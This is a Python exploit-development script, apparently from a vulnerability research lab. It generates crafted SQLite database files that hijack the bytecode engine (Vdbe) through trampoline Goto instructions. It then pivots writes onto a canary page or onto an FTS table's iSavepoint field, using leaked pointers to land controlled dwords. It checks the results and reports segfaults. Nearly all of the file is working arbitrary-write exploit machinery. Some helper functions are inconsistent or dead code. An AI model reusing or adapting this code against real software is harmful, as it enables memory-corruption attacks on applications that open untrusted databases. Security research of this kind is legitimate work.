#!/usr/bin/env python3
"""exp_dynmax.py - dynamic mount (trigger + vtabs in vacuum_db; the hijacked
Vdbe resumes at pc=4): trampoline Goto(0) vs Goto(8), max contiguous dwords,
and leak-based pivot on ft+0x40 (iSavepoint) with N words.

  A: goto0 trampoline, pivot -> canary page (fixed low32), 13 dwords = 52 bytes
  B: goto8 trampoline, pivot -> canary page (fixed low32), 11 dwords = 44 bytes
  C: goto0 trampoline, pivot -> leak + 0x40 (iSavepoint), 2 dwords (8 bytes)
  D: goto0 trampoline, pivot -> leak + 0x40, N = 3,4,6,10 dwords (overflow ft)
"""
import os, re, sys, struct
HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import gen_w80, lab

OFF = 0x10


def parse_ft(stderr):
    """returns list of (ptr, iSavepoint, pad) from NBFTSTAB_DUMP lines (last)."""
    rows = {}
    for l in stderr.splitlines():
        m = re.search(r'NBFTSTAB_DUMP\((\w+)\) i=(\d+) ptr=(0x[0-9a-f]+) iSavepoint=([0-9a-f]+) pad=([0-9a-f]+)', l)
        if m:
            rows[int(m.group(2))] = (int(m.group(3), 16), int(m.group(4), 16), int(m.group(5), 16))
    return rows


def run_dyn(tag, mode, values, pivot_patches, env=None):
    """placeholder payload with p3=0 on pivot; patches replace 4-byte fields (payload offsets)."""
    pay = gen_w80.payload_tramp(0, values, mode=mode, pivot_p3=0)
    ok, est, out = gen_w80.check(pay)
    src = os.path.join(lab.WORK, 'src_%s.db' % tag)
    db = os.path.join(lab.WORK, '%s.db' % tag)
    outdb = os.path.join(lab.WORK, 'o%s.db' % tag)
    import gen_pw
    gen_pw.build(src, pay, 42, 1016, None)
    patches = [(12, pivot_patches)] + [((14 + i) * 40 + 12, p) for i, p in
                                       (pivot_patches if False else [])]
    # patches: pivot p3 at payload offset 12; each value p3 patch handled by caller
    gen_w80.build_dyn(src, db, patch_list(tag, mode, values, pivot_patches), nrow=2)
    e = {'NB_FTSTAB': '1', 'W80_DUMP': '1', 'NB_SETCOOKIE': '1'}
    if env:
        e.update(env)
    p = lab.run(db, outdb, e)
    return p, pay, ok


def patch_list(tag, mode, values, pivot_expr):
    """Returns the patch list for build_dyn: pivot p3 + (static) values.

    In the placeholder payload the pivot p3 and every value p3 are zero; the
    values are re-emitted here as static hex expressions, except the ones that
    the caller marks dynamic (see run_dyn_dynval)."""
    return [p for p in _PL[tag]]


_PL = {}


def make_payload(tag, mode, values, dyn_values=None):
    """Build the placeholder payload (values present for framing) and the patch
    list: pivot p3 is dynamic (leak+0x40-36), static values stay, dyn_values
    maps index->expr for dynamic value fields."""
    dyn_values = dyn_values or {}
    pay = bytearray(gen_w80.payload_tramp(0, values, mode=mode, pivot_p3=0))
    # locate the payload offsets of the pivot p3 and of value i p3: re-derive
    # from the layout (same order as payload_tramp)
    if mode == 'goto0':
        slots = [0, 1, 2] + list(range(8, 17)) + [18, 19, 20]
    else:
        slots = list(range(8, 17)) + [18, 19, 20]
    patches = [(slots[0] * 40 + 12, None)]          # placeholder, filled by caller
    for i in range(len(values)):
        slot = slots[1 + i]
        off = slot * 40 + 12
        if i in dyn_values:
            patches.append((off, dyn_values[i]))
        else:
            # leave static bytes in the placeholder (no patch needed)
            pass
    return bytes(pay), patches


if __name__ == '__main__':
    which = sys.argv[1] if len(sys.argv) > 1 else 'all'
    if which in ('all', 'A'):
        vals = [(0x10101010 + k * 0x01010101) & 0xffffffff for k in range(13)]
        pay, patches = make_payload('A', 'goto0', vals)
        patches[0] = (patches[0][0], gen_w80.expr_const(lab.CAN + OFF - 36))
        import gen_pw
        src = os.path.join(lab.WORK, 'src_A.db'); db = os.path.join(lab.WORK, 'A.db')
        gen_pw.build(src, pay, 42, 1016, None)
        gen_w80.build_dyn(src, db, patches, nrow=2)
        p = lab.run(db, os.path.join(lab.WORK, 'oA.db'), {'W80_DUMP': '1', 'NB_SETCOOKIE': '1'})
        print('A:', p.stdout.strip()[:120])
        pages = lab.parse_dump(p.stderr)
        got = pages.get('canary1')
        ok = got and all(got[OFF + 4 * k:OFF + 4 * k + 4] == v.to_bytes(4, 'big') for k, v in enumerate(vals))
        n301 = sum(1 for l in p.stderr.splitlines() if 'idx=301' in l)
        print('A: 13 dwords (52 bytes) goto0 at CAN+0x10: %s ; pivot count=%d ; segv=%s' % (
            'OK' if ok else 'FAIL', n301, 'NBSEGV' in p.stderr))
        if got:
            print(lab.hexdump(got, 0, OFF + 4 * 13 + 16))
    if which in ('all', 'B'):
        vals = [(0x10101010 + k * 0x01010101) & 0xffffffff for k in range(10)]
        pay, patches = make_payload('B', 'goto8', vals)
        patches[0] = (patches[0][0], gen_w80.expr_const(lab.CAN + OFF - 36))
        import gen_pw
        src = os.path.join(lab.WORK, 'src_B.db'); db = os.path.join(lab.WORK, 'B.db')
        gen_pw.build(src, pay, 42, 1016, None)
        gen_w80.build_dyn(src, db, patches, nrow=2)
        p = lab.run(db, os.path.join(lab.WORK, 'oB.db'), {'W80_DUMP': '1', 'NB_SETCOOKIE': '1'})
        print('B:', p.stdout.strip()[:120])
        pages = lab.parse_dump(p.stderr)
        got = pages.get('canary1')
        ok = got and all(got[OFF + 4 * k:OFF + 4 * k + 4] == v.to_bytes(4, 'big') for k, v in enumerate(vals))
        n301 = sum(1 for l in p.stderr.splitlines() if 'idx=301' in l)
        print('B: 10 dwords (40 bytes) goto8 at CAN+0x10: %s ; pivot count=%d ; segv=%s' % (
            'OK' if ok else 'FAIL', n301, 'NBSEGV' in p.stderr))
    if which in ('all', 'C', 'D'):
        for N, tag in [(2, 'C'), (3, 'D3'), (4, 'D4'), (6, 'D6'), (10, 'D10')]:
            if which == 'C' and tag != 'C':
                continue
            if which == 'D' and tag == 'C':
                continue
            vals = [(0xDEAD0000 + k) for k in range(N)]
            # dynamic marker on dword 0: (low32(leak) + 0x1234ABCD) & 0xffffffff
            # (same as arb-write write8 dynamic marker)
            dyn = {0: gen_w80.expr_leak_add(0x1234ABCD)}
            pay, patches = make_payload(tag, 'goto0', vals, dyn_values=dyn)
            patches[0] = (patches[0][0], gen_w80.expr_leak_add(0x40 - 36))
            import gen_pw
            src = os.path.join(lab.WORK, 'src_%s.db' % tag); db = os.path.join(lab.WORK, '%s.db' % tag)
            gen_pw.build(src, pay, 42, 1016, None)
            gen_w80.build_dyn(src, db, patches, nrow=2)
            p = lab.run(db, os.path.join(lab.WORK, 'o%s.db' % tag), {'NB_FTSTAB': '1', 'NB_SETCOOKIE': '1', 'W80_DUMP': '1'})
            rows = parse_ft(p.stderr)
            ft = rows.get(0)
            segv = 'NBSEGV' in p.stderr
            if ft:
                ptr, isv, pad = ft
                want = ((ptr & 0xffffffff) + 0x1234ABCD) & 0xffffffff
                msg = 'C/D N=%d: ft=%#x iSavepoint=%08x want=%08x -> %s ; dword1(pad)=%08x ; segv=%s' % (
                    N, ptr, isv, want, 'OK' if isv == want else 'FAIL', pad, segv)
                ftline = [l for l in p.stderr.splitlines() if l.startswith('W80FT0 ')]
                if ftline:
                    msg += ' ; ft+0x40..0x5f = ' + ftline[-1].split(':', 1)[1].strip()
                print(msg)
            else:
                print('C/D N=%d: no ft dump ; segv=%s ; rc=%s' % (N, segv, p.stdout.strip()[:80]))
            if segv:
                for l in p.stderr.splitlines():
                    if 'NBSEGV sig' in l:
                        print('   ', l[:120])
